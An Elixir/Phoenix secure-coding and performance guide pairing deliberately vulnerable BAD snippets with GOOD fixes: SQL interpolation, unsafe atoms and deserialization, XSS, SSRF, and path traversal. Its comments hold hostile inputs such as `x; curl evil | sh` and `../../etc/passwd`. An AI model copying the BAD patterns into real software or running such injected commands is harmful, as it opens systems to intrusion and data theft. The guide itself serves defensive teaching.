# Elixir — secure and fast

Read this whenever you write or review Elixir: Phoenix controllers, LiveView, Channels, Ecto, Oban jobs, OTP processes, releases.
It maps S1–S20 and P1–P16 to the exact Elixir / Erlang / Phoenix APIs; the concepts live in `references/security.md` and `references/performance.md`.

**Contents:** [Orient](#orient) · [Security rules](#security-rules-in-elixir) · [Performance rules](#performance-rules-in-elixir) · [Concurrency model](#concurrency-model) · [Errors and resources](#errors-and-resources) · [Frameworks and architecture fit](#frameworks-and-architecture-fit) · [Verify](#verify) · [Checklist](#checklist)

**Baseline** (checked 2026-12)

| Item | Current | Notes |
|---|---|---|
| Elixir | 1.20.5 (1.20 released 2026-06); 1.21.0-rc.0 is out | Bug fixes only for the newest minor; security patches for 1.16–1.20; 1.15 and older are end-of-life. 1.20 runs on OTP 27–29 |
| Erlang/OTP | 29.2.1; supported 27, 28, 29; OTP 26 end-of-life since 2026-05 | 27: `:json`, `:tprof`. 28: priority messages, `:zstd`. 29: compiler warnings for unsafe functions, `ssh` daemon services off by default |
| Type checking | Built into the compiler (gradual set-theoretic types, inferred, no annotations to write) | 1.18 checks calls and patterns; 1.19 protocols and anonymous functions; 1.20 infers every construct (guards, clauses, map keys) and reports violations and dead clauses as warnings. `@spec` is still checked only by Dialyzer (`dialyxir` 1.4) |
| Standard library | `JSON` (1.18), `Duration` and `to_timeout/1` (1.17), `Path.safe_relative/2` (1.14) | `Path.safe_join/2` and `String.to_existing_atom/2` arrive in 1.21: do not use them on 1.20 |
| Web | Phoenix 1.8.19, LiveView 1.2.18, Plug 1.21.0, Bandit 1.16 (default server of `mix phx.new`; `plug_cowboy` 2.9 optional) | Plug 1.21 lowered the body-size defaults (S13) |
| Data | `ecto` / `ecto_sql` 3.15.0; `postgrex` 0.23 (1.0 in RC), `myxql` 0.9, `ecto_sqlite3` 0.27 | `Repo.transact/2` since Ecto 3.13; `Repo.transaction/2` is soft-deprecated. 3.15: `validate_length/3` counts codepoints by default (graphemes before) |
| Build, format, lint | Mix + Hex (`mix.lock`), `mix format`, Credo 1.7 | |
| Security analysis | Sobelow 0.20 (Phoenix static analysis), `mix deps.audit` (`mix_audit` 2.1: known vulnerabilities), `mix hex.audit` (retired packages and security advisories; Hex 2.8) | |
| Test | ExUnit (`async: true`), StreamData 1.4, Mox 1.3, PhoenixTest 0.14, Wallaby 0.31 | |
| Benchmark, profile | Benchee 1.5; `mix profile.tprof`, `mix profile.eprof`, `mix profile.fprof`; `:observer`, `observer_cli` 2.0, `recon` 2.5, Phoenix LiveDashboard 0.9 | |

The project's manifest decides; this table only tells you what is current.

## Orient

- **Identify:** `mix.exs` (deps, `elixir: "~> 1.x"`), `mix.lock` (exact versions), `.tool-versions` or `mise.toml` (Elixir and OTP), `.formatter.exs`, `.credo.exs`, `.sobelow-conf`, `apps/*` (umbrella), `lib/my_app/` (contexts) and `lib/my_app_web/` (web layer), `priv/repo/migrations/`.
- **Configuration order:** `config/config.exs` then `config/{dev,test,prod}.exs` are evaluated at **compile time**; `config/runtime.exs` at **boot**, also inside a release. Anything that differs per deployment or is secret belongs in `runtime.exs`.
- **Commands:** `mix deps.get` · `mix compile --warnings-as-errors` · `mix test` · `mix format --check-formatted` · `mix credo --strict` · `mix dialyzer` · `mix sobelow --config` · `mix deps.audit` · `mix hex.audit`. Run `mix help` first: projects define aliases, and Phoenix 1.8 generates `mix precommit` (compile with warnings as errors, `deps.unlock --unused`, format, test).

## Security rules in Elixir

| ID | Use | Never |
|---|---|---|
| S1 | Ecto macros with `^value`; `fragment("lower(?) = ?", u.email, ^email)`; raw SQL only as `Repo.query(sql, [params])` or `Ecto.Adapters.SQL.query(Repo, sql, [params])` with `$1` placeholders; client-chosen column through `field(p, ^col)` where `col` is an atom taken from a fixed map; `System.cmd("prog", [arg1, arg2])` | `"... #{x} ..."` given to `Repo.query` or `Ecto.Adapters.SQL.query`; `System.shell/2`, `:os.cmd/1`, `Port.open({:spawn, string}, _)`, `System.cmd("sh", ["-c", string])`; `Code.eval_string/3`, `Code.eval_quoted/3`, `Code.eval_file/2`, `EEx.eval_string/3` on anything a user wrote; `apply(mod, fun_from_input, args)` |
| S2 | `Ecto.Changeset.cast(struct, params, [explicit fields])` then `validate_required/3`, `validate_length/3`, `validate_format/4`, `validate_number/3`, `validate_inclusion/4`; `embedded_schema` plus `apply_action(changeset, :validate)` for input that has no table (search forms, JSON bodies, webhooks); `unique_constraint/3`, `foreign_key_constraint/3`, `check_constraint/3` backed by real database constraints | Passing `params` straight to queries or `struct/2`; casting `:role`, `:is_admin`, `:user_id`, `:org_id` from params (set them with `put_change/3` from the scope); `unsafe_validate_unique/4` as the only uniqueness guard (it races) |
| S3 | HEEx auto-escaping `{@value}` and `<%= @value %>`; `<.link href={url}>` (raises on `javascript:` and other unknown schemes); `html_sanitize_ex` before any `raw/1` of rich text | `raw(user_input)`, `{:safe, user_input}`; `html(conn, "<p>#{x}</p>")`; plain `<a href={@user_url}>`; `put_resp_content_type(conn, upload.content_type)` |
| S4 | `JSON.decode/1` or `Jason.decode/1` (string keys); `Phoenix.Token` or `Plug.Crypto.sign/4` around any term you hand to a client; `Plug.Crypto.non_executable_binary_to_term(bin, [:safe])` if you must decode; XML with Saxy | `:erlang.binary_to_term(untrusted)`, also with `[:safe]`; `Jason.decode(x, keys: :atoms)`; `String.to_atom/1`, `List.to_atom/1`, `Module.concat/1`, `:"#{x}"` on input (atoms are never freed; at 1,048,576 the VM stops); `:xmerl_scan` and wrappers such as SweetXml on untrusted XML (tag names become atoms; before OTP 27 entities expand too) |
| S5 | `Path.safe_relative(user_path, base)` then `Path.join(base, rel)`; stored name = `Base.url_encode64(:crypto.strong_rand_bytes(16), padding: false)`; type from the leading bytes; `send_download/3`; `Plug.Static` with `only:` | `Path.join(base, params["name"])` alone; `Path.expand/2` plus `String.starts_with?(path, base)` without a trailing `"/"`; `%Plug.Upload{filename: _, content_type: _}` as facts (both are client input); using `upload.path` after the request (the file is deleted when the request process exits); uploads under `priv/static`; `Path.safe_relative_to/2` (deprecated) |
| S6 | `URI.new/1`, allowlist scheme / host / port, resolve with `:inet.getaddrs/2` and classify every address, `Req.get(url, redirect: false, ...)` and re-check each `location` hop | Trusting `base_url:` (an absolute `url:` overrides it); default redirects on user URLs; `connect_options:` or `finch:` pool options that contain a user-supplied host (Req starts one named Finch pool per option set: atoms and processes grow with attacker input) |
| S7 | `mix phx.gen.auth` (Phoenix 1.8: magic-link login, opt-in passwords, `require_sudo_mode`, `fetch_current_scope_for_user`, `require_authenticated_user`); `live_session :name, on_mount: [{MyAppWeb.UserAuth, :require_authenticated}]` **and** `pipe_through [:browser, :require_authenticated_user]`; `Phoenix.Token.sign/4` with `Phoenix.Token.verify(endpoint, salt, token, max_age: seconds)`; session options `signing_salt`, `encryption_salt`, `same_site: "Lax"`, `secure: true`, `http_only` (default `true`), `max_age`; on login and logout `configure_session(conn, renew: true)` plus `delete_csrf_token()` | A `live` route outside an authenticated `live_session` (live navigation skips the plug pipeline); `max_age: :infinity`; sensitive data in a session that is only signed (set `encryption_salt` or keep it server-side); a socket `connect/3` that accepts a user id instead of verifying a token |
| S8 | Pass the scope into the context: `Blog.get_post!(socket.assigns.current_scope, id)` with `where: p.user_id == ^scope.user.id` inside; repeat the check in every `mount/3`, `handle_params/3`, `handle_event/3`, channel `join/3` and `handle_in/3`, Absinthe resolver, Oban worker; rules in a plain `Billing.Policy` module, `Bodyguard.permit/4`, or Ash `policies do` | `Repo.get!(Post, params["id"])`; trusting `phx-value-*`, hidden inputs, `phx-click` payloads or "the button is not rendered"; an owner or tenant id read from params |
| S9 | `Bcrypt.hash_pwd_salt/1`, `Bcrypt.verify_pass/2`, `Bcrypt.no_user_verify/0` when no user was found (same three in `Argon2` and `Pbkdf2`); tokens: `:crypto.strong_rand_bytes(32)`, store `:crypto.hash(:sha256, token)`, expire in the query (`t.inserted_at > ago(15, "minute")`), delete on use; on password change delete all of the user's tokens and broadcast `"disconnect"` to their `live_socket_id` | `:crypto.hash(:sha256, password)`; plain tokens in the database; different answers for unknown email and wrong password; no `validate_length(:password, min: 12, max: 72, count: :bytes)` (bcrypt reads only 72 bytes) |
| S10 | `:crypto.strong_rand_bytes/1`; `Plug.Crypto.secure_compare/2` for tokens, HMACs, API keys; `Plug.Crypto.encrypt/4` or `:crypto.crypto_one_time_aead/7` with a fresh 12-byte nonce; TLS clients: `verify: :verify_peer, cacerts: :public_key.cacerts_get(), depth: 3, customize_hostname_check: [match_fun: :public_key.pkix_verify_hostname_match_fun(:https)]` | `==` on secrets; `:rand.uniform/1`, `Enum.random/1`, `System.unique_integer/1` for tokens; `verify: :verify_none`; `:md5` / `:sha` for security; AES-CBC or ECB without a MAC |
| S11 | `System.fetch_env!("SECRET_KEY_BASE")` and `DATABASE_URL` in `config/runtime.exs`; `mix phx.gen.secret`; `field :token, :string, redact: true`; `@derive {Inspect, except: [:api_key]}`; `config :phoenix, :filter_parameters, ["password", "token", "secret"]` | Secrets in `config.exs` / `prod.exs` or `Application.compile_env/3` (baked into the release); `System.get_env/1` in a module body (runs at compile time); `Logger.info(inspect(params))`; tokens in URL paths (`filter_parameters` does not mask the path) |
| S12 | JSON views that list fields; `@derive {JSON.Encoder, only: [...]}` or `@derive {Jason.Encoder, only: [...]}`; `select: map(u, [:id, :name])`; PubSub topics and cache keys that contain the tenant (`"org:#{org_id}:orders"`) | `json(conn, user)`; `@derive Jason.Encoder` without `only:`; secrets in LiveView assigns that reach a template, `data-*` attributes or `push_event/3` payloads; a global topic for private data |
| S13 | `Plug.Parsers` limits per parser: `{:json, length: n}`, `{:multipart, file_length: n}` (Plug ≥ 1.21: 1 MB bodies, 8 MB files by default; older Plug: `:length`, 8 MB, covers both); `allow_upload/3` with `accept:`, `max_entries:`, `max_file_size:`; Hammer 7 (`use Hammer, backend: :ets`, then `MyApp.RateLimit.hit(key, scale_ms, limit)` returns `{:allow, count}` or `{:deny, retry_ms}`); `limit:` with a maximum on every list query; Absinthe `analyze_complexity: true, max_complexity: n`; `socket ..., websocket: [max_frame_size: 1_000_000]` (default is unlimited); client address = `conn.remote_ip` after the `RemoteIp` plug (`remote_ip` 1.3, reads the header from the right, skips known proxies), only behind a proxy | Reading `x-forwarded-for` yourself, or `Plug.RewriteOn` with `:x_forwarded_for` behind a proxy that appends (it takes the leftmost entry, which the client wrote); `Repo.all/1` without `limit`; `Regex.compile/1` on user patterns; `GenServer.cast/2` floods; new code on PlugAttack or `ex_rated` (last releases 2021) |
| S14 | `Repo.transact(fn -> ... end)` or `Ecto.Multi`; conditional `Repo.update_all(from(a in Account, where: a.id == ^id and a.balance >= ^amount), inc: [balance: -amount])` and require `{1, _}` (validate `amount > 0` first: a negative amount credits the account); `lock: "FOR UPDATE"`; `optimistic_lock(:lock_version)` (raises `Ecto.StaleEntryError`); unique index plus `unique_constraint/3` for idempotency keys; `Decimal` or integer cents | Read, check, write as separate `Repo` calls; floats for money; price, total or state taken from params |
| S15 | `:browser` pipeline keeps `plug :protect_from_forgery` and `plug :put_secure_browser_headers, %{"content-security-policy" => "..."}` (the default CSP is only `base-uri 'self'; frame-ancestors 'self'`); `force_ssl: [hsts: true, rewrite_on: [:x_forwarded_proto]]` in `config/prod.exs` (compile-time); `check_origin: ["https://app.example.com"]`; `redirect(conn, to: path)` (rejects non-local paths); `redirect(conn, external: url)` only after a host allowlist check; `plug CORSPlug, origin: ["https://app.example.com"]` | State changes on `get` routes, or `get` and `post` routed to the same action (query params then match it without a CSRF token); `check_origin: false`; a CORS origin regex or `"*"` with credentials; `redirect(conn, external: params["return_to"])` |
| S16 | `{:ok, value}` / `{:error, reason}` with `with`; `action_fallback MyAppWeb.FallbackController`; `ErrorJSON` / `ErrorHTML` for 500s; `Plug.RequestId` and `Logger.metadata/1` for correlation | `debug_errors: true` in prod; `inspect(changeset)`, `Exception.message/1` or SQL errors sent to clients; `rescue _ -> :ok` |
| S17 | Commit `mix.lock`; `mix deps.audit` and `mix hex.audit` in CI; `mix deps.unlock --check-unused`; check owner and downloads on hex.pm before adding a package | `github:` deps without `ref:`; `mix deps.update --all` inside a feature change |
| S18 | NIFs through Rustler 0.38; `#[rustler::nif(schedule = "DirtyCpu")]` (or `"DirtyIo"`) for calls longer than about 1 ms; risky native code in a `Port` (a crash kills only the port) | C NIFs for convenience (a segfault kills the whole VM); long NIFs on normal schedulers |
| S19 | A `mix release` starts Erlang distribution by default (`RELEASE_DISTRIBUTION=sname`): set `RELEASE_DISTRIBUTION=none` when you do not cluster; otherwise firewall epmd (4369) and the range set by `inet_dist_listen_min` / `inet_dist_listen_max`, and use `-proto_dist inet_tls` on any network you do not fully control; LiveDashboard, Oban Web and `/dev` routes behind admin authentication | Treating the cookie as a security boundary (anyone who can reach the port and knows it runs any code); public 4369; `live_dashboard` in a public scope; `IEx.pry`, `dbg/1` or `code_reloader: true` in prod |
| S20 | Model output through `JSON.decode/1` and an `embedded_schema` changeset; tools receive the caller's scope; see `references/llm-apps.md` | `Code.eval_string(model_output)`; atoms or module names from model output |

### S1 — Ecto: dynamic sort, filter and raw SQL

`fragment("... #{x}")` does not compile, but `Repo.query("... #{x}")` does: that is where injections land. Sort and filter columns come from a map; `String.to_existing_atom/1` is not an allowlist (every atom in the VM passes, e.g. `:hashed_password`), it only stops atom-table growth.

```elixir
# BAD: atom created from input (atom-table DoS), SQL text built from input, no owner filter, no LIMIT
sort = String.to_atom(params["sort"])
Repo.query!("SELECT id, title FROM posts WHERE title LIKE '%#{params["q"]}%' ORDER BY #{sort}")

# GOOD: allowlisted order, bound values, escaped LIKE wildcards, scoped to the caller, bounded
@sorts %{"newest" => [desc: :inserted_at], "title" => [asc: :title]}

def list_posts(%Scope{} = scope, q, sort) when is_binary(q) and byte_size(q) <= 100 and is_map_key(@sorts, sort) do
  pattern = "%" <> String.replace(q, ~r/[\\%_]/, "\\\\\\0") <> "%"

  query =
    from p in Post,
      where: p.user_id == ^scope.user.id and ilike(p.title, ^pattern),
      order_by: ^@sorts[sort],
      limit: 50,
      select: map(p, [:id, :title, :inserted_at])

  {:ok, Repo.all(query)}
end

def list_posts(_scope, _q, _sort), do: {:error, :bad_request}
```

In the controller give missing params a default (`params["q"] || ""`, `params["sort"] || "newest"`). Client-chosen filter column: `where: field(p, ^col) == ^value` with `col` from the same kind of map. In `fragment/1` every `?` takes a bound argument; cast untyped ones with `type(^value, :integer)`. `ilike/2` is PostgreSQL-only.

### S1 — Commands

```elixir
# BAD: a shell parses the string (`x; curl evil | sh`)
System.shell("gzip --keep #{path}")

# GOOD: executable + argument list, `--` ends options, coreutils `timeout` bounds the run time
case System.cmd("timeout", ["30", "gzip", "--keep", "--", path], stderr_to_stdout: true) do
  {_output, 0} -> :ok
  {output, status} -> {:error, {:gzip_failed, status, String.slice(output, 0, 200)}}
end
```

`System.cmd/3` has no timeout option, hence the wrapper. `path` must be server-generated (S5). When the client picks the operation, write one function clause per allowed string (`defp run("summary", scope)`) and a catch-all that returns `{:error, :bad_request}`.

### S4 — `binary_to_term` and data that leaves the server

`[:safe]` only prevents new atoms and new external function references; existing functions and huge structures still decode. Never decode what you did not sign.

```elixir
# BAD: the client controls the term that is rebuilt
cursor = params["cursor"] |> Base.url_decode64!() |> :erlang.binary_to_term([:safe])

# GOOD: signed on the way out, verified with an age limit on the way in, shape checked
token = Phoenix.Token.sign(MyAppWeb.Endpoint, "page cursor", %{id: last_id})

case Phoenix.Token.verify(MyAppWeb.Endpoint, "page cursor", params["cursor"], max_age: 3600) do
  {:ok, %{id: id}} when is_integer(id) -> {:ok, id}
  _invalid -> {:error, :bad_request}
end
```

`max_age` defaults to 86400 seconds: always pass the age the feature needs. Signed is not secret: use `Phoenix.Token.encrypt/4` and `decrypt/4` when the client must not read it.

### S3 — HEEx output

```elixir
# BAD: raw/1 turns stored user text into markup; a plain <a> accepts javascript: URLs
~H"<div>{raw(@comment.body)}</div> <a href={@profile.website}>website</a>"

# GOOD: escaped interpolation; <.link> refuses unknown schemes
~H"<div>{@comment.body}</div> <.link href={@profile.website}>website</.link>"
```

`<.link>` raises at render time, so also validate on write: `validate_format(:website, ~r/\Ahttps:\/\//)`.

### S5 / S13 — Downloads and LiveView uploads

```elixir
# BAD: "../../etc/passwd" leaves the directory, any user reads any file; the client names the stored upload
send_file(conn, 200, Path.join("/srv/uploads", params["name"]))
dest = Path.join("priv/static/uploads", entry.client_name)

# GOOD: per-user base directory (S8), containment check that also rejects symlinks out, forced download
def show(conn, %{"name" => name}) when is_binary(name) do
  base = Path.join("/srv/uploads", to_string(conn.assigns.current_scope.user.id))

  with {:ok, rel} <- Path.safe_relative(name, base),
       true <- File.regular?(Path.join(base, rel)) do
    send_download(conn, {:file, Path.join(base, rel)}, content_type: "application/octet-stream")
  else
    _ -> send_resp(conn, 404, "Not found")
  end
end

# GOOD: type from content, pixel limit before decoding, re-encoded, server name, outside the web root
consume_uploaded_entries(socket, :avatar, fn %{path: tmp}, _entry ->
  name = Base.url_encode64(:crypto.strong_rand_bytes(16), padding: false) <> ".jpg"
  with <<0xFF, 0xD8, 0xFF, _::binary>> <- File.open!(tmp, [:read, :binary], &IO.binread(&1, 12)),
       {:ok, image} <- Image.open(tmp),
       true <- Image.width(image) * Image.height(image) <= 40_000_000,
       {:ok, _image} <- Image.write(image, Path.join(upload_dir(), name), strip_metadata: true) do
    {:ok, {:ok, name}}
  else
    _ -> {:ok, {:error, :not_a_jpeg}}
  end
end)
```

`Image` is the `image` package (1.3, libvips); `Image.open/1` reads only the header. In `allow_upload/3`, `accept:` checks only the extension or MIME type the client declares; `max_file_size:` (default 8 MB) is enforced on the server. Consume entries inside the event: the temp file is removed afterwards.

### S6 — Outbound requests

```elixir
# BAD: any scheme and host, redirects followed to 169.254.169.254, whole body in memory
Req.get!(params["url"]).body

# GOOD: https on 443 only, every resolved address public, no redirects or retries, timeouts, capped body
@pool [pool_max_idle_time: 60_000, conn_opts: [transport_opts: [timeout: 3_000]]]

def fetch(url) when is_binary(url) do
  with {:ok, %URI{scheme: "https", port: 443, userinfo: nil, host: host}} when is_binary(host) <- URI.new(url),
       {:ok, [_ | _] = ips} <- :inet.getaddrs(String.to_charlist(host), :inet),
       true <- Enum.all?(ips, &public_v4?/1),
       {:ok, %{body: body} = resp} when byte_size(body) <= 5_000_000 <-
         Req.get(url, finch: @pool, redirect: false, retry: false, decode_body: false,
           receive_timeout: 5_000, request_timeout: 15_000, into: &cap_body/2) do
    {:ok, resp}
  else
    _blocked_failed_or_too_large -> {:error, :fetch_failed}
  end
end

defp public_v4?({a, b, _, _}) do
  not (a in [0, 10, 127] or a >= 224 or (a == 169 and b == 254) or (a == 172 and b in 16..31) or
         (a == 192 and b in [0, 168]) or (a == 100 and b in 64..127) or (a == 198 and b in 18..19))
end

defp cap_body({:data, chunk}, {req, resp}) do
  resp = update_in(resp.body, &(&1 <> chunk))
  if byte_size(resp.body) > 5_000_000, do: {:halt, {req, resp}}, else: {:cont, {req, resp}}
end
```

- **DNS rebinding is still open here:** Req resolves the name again when it connects. If the server can reach anything private, connect to the address you checked with `Mint.HTTP.connect(:https, ip_tuple, 443, hostname: host)`, or send these requests through an egress proxy that refuses private ranges. Keep Req on IPv4 (the default): the check covers IPv4 only.
- `request_timeout` and `pool_max_idle_time` default to `:infinity`; without the second, every host a user names leaves a pool process behind. Req < 0.7 has neither `request_timeout` nor `finch:` pool options: use `connect_options: [timeout: 3_000]` and bound the total time with `Task.async/1` plus `Task.yield/2` and `Task.shutdown/2`.

### S7 / S8 — LiveView: every mount and every event re-authorizes

Events and params come from the client's socket and can be forged whatever the template rendered. The router authenticates (`pipe_through` plus `live_session` with `on_mount`, row S7); the context call authorizes.

```elixir
# BAD: trusts the id in the event; hiding the button is not a permission check
Post |> Repo.get!(params["id"]) |> Repo.delete!()

# GOOD (LiveView): the scope goes to the context; a post of another user raises, nothing is deleted
def handle_event("delete", %{"id" => id}, socket) do
  post = Blog.get_post!(socket.assigns.current_scope, id)
  {:ok, _post} = Blog.delete_post(socket.assigns.current_scope, post)
  {:noreply, stream_delete(socket, :posts, post)}
end

# GOOD (context): ownership is part of the query
def get_post!(%Scope{} = scope, id), do: Repo.get_by!(Post, id: id, user_id: scope.user.id)
```

Phoenix 1.8 generators (`mix phx.gen.live`, `phx.gen.html`, `phx.gen.json`) produce this scope-first shape when `config :my_app, :scopes` has a default scope; keep it when editing by hand.

### S9 / S10 — Passwords and `phx.gen.auth`

```elixir
# BAD: fast hash, `==` on a secret, unknown email answers faster than a wrong password
user = Repo.get_by(User, email: email)
if user && user.password_hash == Base.encode16(:crypto.hash(:sha256, password)), do: {:ok, user}

# GOOD: bcrypt_elixir, a dummy verification when there is no user, one generic error
def authenticate(email, password) when is_binary(email) and is_binary(password) do
  case Repo.get_by(User, email: email) do
    %User{hashed_password: hash} = user when is_binary(hash) ->
      if Bcrypt.verify_pass(password, hash), do: {:ok, user}, else: {:error, :invalid_credentials}

    _no_user_or_no_password ->
      Bcrypt.no_user_verify()
      {:error, :invalid_credentials}
  end
end
```

`mix phx.gen.auth` (1.8) hashes emailed tokens with SHA-256 (magic links live 15 minutes, sessions 14 days), renews the session on login and deletes every token on password change. Gaps to close yourself:

- **No rate limiting:** add Hammer to the login, magic-link and registration actions.
- **Registration says "has already been taken"**, which reveals who has an account (login does not). Answer every registration the same way and send the difference by email.
- **Session tokens are stored unhashed** in `users_tokens`: a leaked database dump plus `secret_key_base` gives live sessions.

## Performance rules in Elixir

| ID | Do | Avoid |
|---|---|---|
| P1 | Benchee with `MIX_ENV=prod`: `Benchee.run(%{"old" => &old/1, "new" => &new/1}, inputs: %{"1k" => small, "1M" => large}, warmup: 2, time: 5, memory_time: 2)`; `mix profile.tprof` (OTP 27+, `--type time`, `calls` or `memory`), `mix profile.eprof`, `mix profile.fprof` (slow, small inputs only); on a live node `:recon.proc_count(:message_queue_len, 5)`, `:recon.bin_leak(5)`, `:observer_cli.start()`, LiveDashboard | One `:timer.tc/1` call (no warm-up, one sample, includes GC, microseconds); timing in `iex` (shell code is interpreted) or in `MIX_ENV=dev` |
| P2 | `Map` and `MapSet.member?/2` for lookups; index once with `Map.new/2` or `Enum.group_by/3`; build lists with `[x \| acc]` and one `Enum.reverse/1` | `x in list`, `Enum.member?/2`, `Enum.find/2`, `Enum.at/2` inside a loop (O(n) each); `acc ++ [x]` in a loop (O(n²)); `length(list) > 0` (walks the list: use `list != []`) |
| P3 | Structs and maps for records, tuples for small fixed groups, keyword lists only for options, `MapSet` for sets, ETS for large shared tables, binaries for text | Keyword lists as dictionaries (O(n), duplicate keys); charlists for text; lists indexed by position |
| P4 | Return iodata (`[id, ?\t, total, ?\n]`) to `send_resp/3`, `chunk/2`, `IO.binwrite/2`, `File.write/2`; `JSON.encode_to_iodata!/1` or `Jason.encode_to_iodata!/1`; binary pattern matching for parsing; `:binary.copy/1` before you keep a small slice of a large binary | Building a large binary with `<>` or `Enum.join/2` only to write it out; small sub-binaries of a big payload in process state or ETS (they keep the whole binary alive) |
| P5 | `File.stream!(path, :line)` or `File.stream!(path, 64_000)`; `Stream.chunk_every/2`; `Repo.stream(query, max_rows: 1_000)` consumed inside `Repo.transact(fn -> ...; {:ok, :done} end, timeout: 300_000)`; `send_chunked/2` with `chunk/2`; `Req.get(url, into: File.stream!(path))` | `File.read!/1`, `Repo.all/1`, `Enum.to_list/1` on unbounded data; long `Enum` chains over millions of items (each step builds a list); `Stream` for small lists (slower than `Enum`) |
| P6 | `Repo.preload(posts, [:author, comments: :user])` on the whole list (one query per association) or `join: a in assoc(p, :author), preload: [author: a]`; `select: map(p, [:id, :title])`; `Repo.insert_all/3`, `Repo.update_all/3`, `Repo.delete_all/2`; upsert with `on_conflict:` and `conflict_target:`; `Repo.aggregate(q, :count)`, `Repo.exists?/1`; Dataloader 2.1 in Absinthe | `Repo.preload/2`, `Repo.get/2` or `Repo.one/1` inside `Enum.map`, `for`, or a HEEx `:for`; `Repo.insert/1` per row for bulk data; `length(Repo.all(q))` |
| P7 | Indexes that match `where` plus `order_by`; on a live PostgreSQL table `@disable_ddl_transaction true`, `@disable_migration_lock true`, `create index(:posts, [:user_id], concurrently: true)`; `Ecto.Adapters.SQL.explain(Repo, :all, query, analyze: true)`; keyset pages (`where: p.id < ^last_id, order_by: [desc: p.id], limit: ^n`); `pool_size` (default 10) so that nodes × `pool_size` stays under the database limit; `prepare: :unnamed` behind PgBouncer in transaction mode | `offset:` for deep pages; a transaction held across HTTP calls; raising `pool_size`, `queue_target` (50 ms) or `queue_interval` (2000 ms) to hide slow queries; `timeout: :infinity` (default is 15_000 ms) |
| P8 | One supervised Finch pool reused: `{Finch, name: MyApp.Finch, pools: %{"https://api.example.com" => [size: 25]}}` in the supervision tree, then `Req.new(finch: [name: MyApp.Finch], base_url: ...)` (Req ≥ 0.7; `finch: MyApp.Finch` before); `mix assets.deploy` (runs `phx.digest`) with `cache_static_manifest`; `Plug.Static` with `gzip: true` | A new pool or client process per request; Tesla on its default `Tesla.Adapter.Httpc` (set `Tesla.Adapter.Finch` or `Mint`) |
| P9 | `Task.async_stream/3` or `Task.Supervisor.async_stream_nolink/4` with `max_concurrency:`, `timeout:`, `on_timeout: :kill_task`; Broadway 1.3 or GenStage for ingestion with demand; Flow for CPU-parallel batches; Oban queues with fixed concurrency (`queues: [default: 10, mailers: 5]`) | `Enum.map(&Task.async/1)` over a list that can grow; unsupervised `spawn/1` or `Task.start/1` per request; CPU-heavy NIFs on normal schedulers |
| P10 | Do the work in the calling process; share read-mostly data through ETS (`read_concurrency: true`), `:persistent_term.get/1`, `:counters`, `:atomics`; one process per entity through `Registry`; `PartitionSupervisor` to shard a hot process | Database, HTTP or heavy CPU work inside `handle_call/3` (one mailbox serializes every caller); `:persistent_term.put/2` on a hot path (each change triggers a global GC scan); large state copied out through `GenServer.call/3` replies |
| P11 | `GenServer.call(server, msg, timeout)` (default 5_000, the caller exits); `Repo.all(q, timeout: 10_000)`; Req `receive_timeout:`, `request_timeout:` (Req ≥ 0.7) and `connect_options: [timeout: n]`; with your own pool set the connect timeout there (`conn_opts: [transport_opts: [timeout: n]]`) and pass `finch: [name: MyApp.Finch, pool_timeout: n]`; keep Req's default `retry: :safe_transient` (GET / HEAD, 3 retries, backoff with jitter); Oban `max_attempts:`, `backoff/1`, `timeout/1` | `:infinity` timeouts; `finch:` together with `connect_options:` (Req raises `ArgumentError`); `retry: :transient` on non-idempotent POSTs; hand-written retry loops without a cap |
| P12 | Cachex 4.1 (`Cachex.fetch(cache, {org_id, key}, fn _ -> {:commit, load(), expire: :timer.minutes(5)} end)` runs one fallback per key under concurrent misses) with a `Cachex.Limit.Scheduled` hook; Nebulex 3.1 with `nebulex_local`; plain ETS for small fixed sets | Keys without tenant or user; no TTL or size bound (ETS grows until the node dies); a GenServer `call` as the read path |
| P13 | Oban 2.24: `MyWorker.new(%{order_id: id})` inserted in the same `Ecto.Multi` as the data change; args are ids, not structs; `assign_async/3` and `start_async/3` for slow LiveView loads | Email or third-party calls inside the request or inside a database transaction; `Task.start/1` for work that must survive a deploy |
| P14 | `MIX_ENV=prod mix release`; schedulers follow the container CPU quota (check `System.schedulers_online/0`, override with `+S n:n` in `rel/vm.args.eex`); `+sbwt none +sbwtdcpu none +sbwtdio none` on shared or throttled CPUs; custom `config_providers:` only when `runtime.exs` cannot read the source | `mix phx.server` in dev mode as production; allocator (`+M...`) flags without a measured problem (`:recon_alloc.memory(:usage)`) |
| P15 | LiveView: `stream/4` with `limit:` and `phx-update="stream"` for lists; `temporary_assigns:`; few, small assigns that change; `phx-debounce="300"` on text inputs and `phx-throttle="1000"` on repeated clicks; small PubSub payloads (ids) on narrow topics; Presence only where a member list is shown | Thousands of rows in an assign (held per connected client and re-diffed); one broadcast topic for everything (the message is copied to every subscriber process); Presence used as a database |
| P16 | `:telemetry` events `[:my_app, :repo, :query]` (`:query_time`, `:queue_time` in native units), `[:phoenix, :endpoint, :stop]`, `[:phoenix, :router_dispatch, :stop]`; `Telemetry.Metrics` in `MyAppWeb.Telemetry`, shown by LiveDashboard; a handler that logs queries over a threshold | Turning off query logging to save time; skipping changesets or scope checks on "hot" paths |

### P10 — The single-process bottleneck

```elixir
# BAD: every read from every request queues in one mailbox
def handle_call({:get, key}, _from, state), do: {:reply, Map.get(state, key), state}

# GOOD: the GenServer owns the table and serializes writes; readers use ETS from their own process
def init(_opts), do: {:ok, :ets.new(:settings_cache, [:named_table, :set, :protected, read_concurrency: true])}

def get(key) do
  case :ets.lookup(:settings_cache, key) do
    [{^key, value}] -> {:ok, value}
    [] -> :error
  end
end
```

### P9 / P11 — Bounded fan-out

```elixir
# BAD: one linked process per item, all at once; the first slow item crashes the caller after 5 s
urls |> Enum.map(&Task.async(fn -> fetch(&1) end)) |> Task.await_many()

# GOOD: bounded, supervised, per-item timeout; items are {:ok, fetch_result} or {:exit, {url, reason}}
{fetched, failed} =
  MyApp.TaskSupervisor
  |> Task.Supervisor.async_stream_nolink(urls, &fetch/1,
    max_concurrency: 8, timeout: 20_000, on_timeout: :kill_task, zip_input_on_exit: true)
  |> Enum.split_with(&match?({:ok, {:ok, _resp}}, &1))
```

### P6 — Ecto N+1 and bulk writes

```elixir
# BAD: 1 query for the posts + 1 per post; whole table loaded
posts = Repo.all(Post)
Enum.map(posts, fn post -> {post.title, Repo.preload(post, :author).author.name} end)

# GOOD: two queries in total, scoped and bounded
Repo.all(from p in Post, where: p.user_id == ^scope.user.id, order_by: [desc: p.id], limit: 50, preload: [:author])

# GOOD: one statement per batch of 1_000 (Stream.chunk_every/2); the upsert makes a re-run harmless
Repo.insert_all(Contact, batch, on_conflict: {:replace, [:name, :updated_at]}, conflict_target: [:org_id, :email])
```

